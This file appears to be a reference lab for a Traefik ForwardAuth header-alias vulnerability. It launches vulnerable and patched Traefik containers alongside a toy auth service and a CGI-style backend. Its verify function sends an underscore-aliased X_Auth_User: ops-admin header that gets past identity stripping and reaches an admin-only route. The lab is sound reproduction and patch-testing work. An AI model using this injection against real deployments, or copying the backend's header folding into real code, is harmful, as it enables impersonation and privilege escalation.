// Reference lab for Traefik GHSA-x677-9fxg-v5c5 / CVE-2026-54763, on the REAL software.
// Traefik's ForwardAuth asks an auth service about each request and copies its X-Auth-User
// (authResponseHeaders) to the backend; a client-sent canonical X-Auth-User is stripped
// (the CVE-2026-33433 fix). Anonymous requests are allowed through with no identity. The
// backend builds CGI-style variables the way PHP-FPM/CGI/WSGI do: header names upper-cased,
// "-" and "_" (and ".") folded to "_", later headers overwriting earlier ones, so X_Auth_User
// and X-Auth-User both become HTTP_X_AUTH_USER. Vulnerable: traefik v3.6.21 (an underscore
// alias passes the strip). Patched: traefik v3.6.22 with the fix the advisory prescribes,
// entryPoints.web.http.underscoreHeadersStrategy=delete (the advisory text calls it
// allowHeadersWithUnderscores; v3.6.22 ships it under this name). The dot form (X.Auth.User,
// CVE-2026-88011) still passes on v3.6.22 and is not asserted here.
// Needs Docker. Containers are labelled loid-reference=1 and removed on close.
import { spawnSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { client } from './_kit.mjs';

export const meta = { playbook: 'identity-header-alias-injection', requires: ['docker'] };
const IMAGES = {
  vulnerable: 'traefik@sha256:850b1b3484519b12353d9679ec3246e63a42df2cc640bf8e6fa50267d589f5a0', // v3.6.21
  patched: 'traefik@sha256:d85749d4d10d970ed2b3a7cb2406d9b9da1cdd6ea975a39c727aab809d73136a', // v3.6.22
  node: 'node@sha256:4e5e4d771c83a7427bf92fa7706b43a3bb0e0374ff2583319a4af2e46e05e694', // 22.23.5-alpine3.25
};

// the auth service: a valid token -> 200 + X-Auth-User; no token -> 200 anonymous (no identity); bad token -> 401
const AUTH = `
const tokens = { 'token-casey': 'casey' };
require('node:http').createServer((req, res) => {
  const m = /^Bearer (.+)$/.exec(req.headers.authorization || '');
  if (!m) return res.end();
  const user = tokens[m[1]];
  if (!user) { res.statusCode = 401; return res.end(); }
  res.setHeader('X-Auth-User', user);
  res.end();
}).listen(8081);`;

// the backend: CGI-style variables (as PHP-FPM, CGI and WSGI build them), identity from HTTP_X_AUTH_USER
const APP = `
const admins = ['ops-admin'];
require('node:http').createServer((req, res) => {
  const env = {};
  for (let i = 0; i < req.rawHeaders.length; i += 2) env['HTTP_' + req.rawHeaders[i].toUpperCase().replace(/[-.]/g, '_')] = req.rawHeaders[i + 1];
  const user = env.HTTP_X_AUTH_USER || null;
  res.setHeader('content-type', 'application/json');
  if (req.url === '/' ) return res.end(JSON.stringify({ routes: ['GET /api/me', 'GET /admin/report  (ops-admin only)'] }));
  if (req.url === '/api/me') return res.end(JSON.stringify({ user }));
  if (req.url === '/admin/report') {
    if (!admins.includes(user)) { res.statusCode = 403; return res.end(JSON.stringify({ error: 'ops-admin only', user })); }
    return res.end(JSON.stringify({ report: 'IDENTITY-ALIAS-MARKER-0d7e', user }));
  }
  res.statusCode = 404; res.end(JSON.stringify({ error: 'not found' }));
}).listen(8080);`;

const DYNAMIC = [
  'http:',
  '  routers:',
  '    app:',
  '      rule: "PathPrefix(`/`)"',
  '      entryPoints: [web]',
  '      middlewares: [sso]',
  '      service: app',
  '  middlewares:',
  '    sso:',
  '      forwardAuth:',
  '        address: "http://auth:8081/verify"',
  '        authResponseHeaders: ["X-Auth-User"]',
  '  services:',
  '    app:',
  '      loadBalancer:',
  '        servers:',
  '          - url: "http://app:8080"',
  '',
].join('\n');

const docker = (...args) => {
  const r = spawnSync('docker', args, { encoding: 'utf8', timeout: 120_000 });
  if (r.status !== 0) throw new Error(`docker ${args[0]}: ${(r.stderr || r.stdout).trim().slice(0, 300)}`);
  return r.stdout.trim();
};

export async function start({ patched }) {
  const id = `loid-ref-alias-${randomBytes(4).toString('hex')}`;
  const dir = mkdtempSync(join(tmpdir(), 'loid-alias-'));
  writeFileSync(join(dir, 'dynamic.yml'), DYNAMIC);
  const cleanup = () => {
    spawnSync('docker', ['rm', '-f', `${id}-proxy`, `${id}-app`, `${id}-auth`], { stdio: 'ignore' });
    spawnSync('docker', ['network', 'rm', id], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
  };
  try {
    docker('network', 'create', '--label', 'loid-reference=1', id);
    docker('run', '-d', '--name', `${id}-auth`, '--network', id, '--network-alias', 'auth', '--label', 'loid-reference=1', IMAGES.node, 'node', '-e', AUTH);
    docker('run', '-d', '--name', `${id}-app`, '--network', id, '--network-alias', 'app', '--label', 'loid-reference=1', IMAGES.node, 'node', '-e', APP);
    docker('create', '--name', `${id}-proxy`, '--network', id, '--label', 'loid-reference=1', '-p', '127.0.0.1::80',
      patched ? IMAGES.patched : IMAGES.vulnerable,
      '--entryPoints.web.address=:80', '--providers.file.filename=/dynamic.yml', '--log.level=ERROR',
      ...(patched ? ['--entryPoints.web.http.underscoreHeadersStrategy=delete'] : []));
    docker('cp', join(dir, 'dynamic.yml'), `${id}-proxy:/dynamic.yml`);
    docker('start', `${id}-proxy`);
    const port = docker('port', `${id}-proxy`, '80/tcp').split('\n')[0].split(':').pop();
    const url = `http://127.0.0.1:${port}`;
    const http = client(url);
    for (let i = 0; ; i++) {
      try {
        if ((await http('GET', '/api/me')).status === 200) break;
      } catch {}
      if (i > 100) throw new Error('lab did not become ready');
      await new Promise((r) => setTimeout(r, 200));
    }
    return { url, close: async () => cleanup() };
  } catch (e) {
    cleanup();
    throw e;
  }
}

export async function verify(base) {
  const http = client(base);
  await http('GET', '/');
  const anon = await http('GET', '/api/me');
  const casey = await http('GET', '/api/me', { token: 'token-casey' });
  // the canonical header is stripped by the proxy (otherwise this is plain unstripped trust, not an alias bypass)
  const canonical = await http('GET', '/admin/report', { headers: { 'X-Auth-User': 'ops-admin' } });
  const canonicalMe = await http('GET', '/api/me', { headers: { 'X-Auth-User': 'ops-admin' } });
  const hit = await http('GET', '/admin/report', { headers: { X_Auth_User: 'ops-admin' } });
  return {
    control: anon.json?.user === null && casey.json?.user === 'casey' && canonical.status === 403 && canonicalMe.json?.user === null,
    controlEvidence: `anonymous user ${anon.json?.user}, casey's token → ${casey.json?.user}, canonical X-Auth-User: ops-admin → /api/me user ${canonicalMe.json?.user}, /admin/report ${canonical.status}`,
    ok: hit.status === 200 && hit.text.includes('IDENTITY-ALIAS-MARKER'),
    evidence: `X_Auth_User: ops-admin → /admin/report ${hit.status}${hit.json?.user !== undefined ? ` (backend user ${hit.json.user})` : ''}`,
    steps: ['canonical-stripped', 'find-identity-header', 'alias-variants', 'verify'],
  };
}
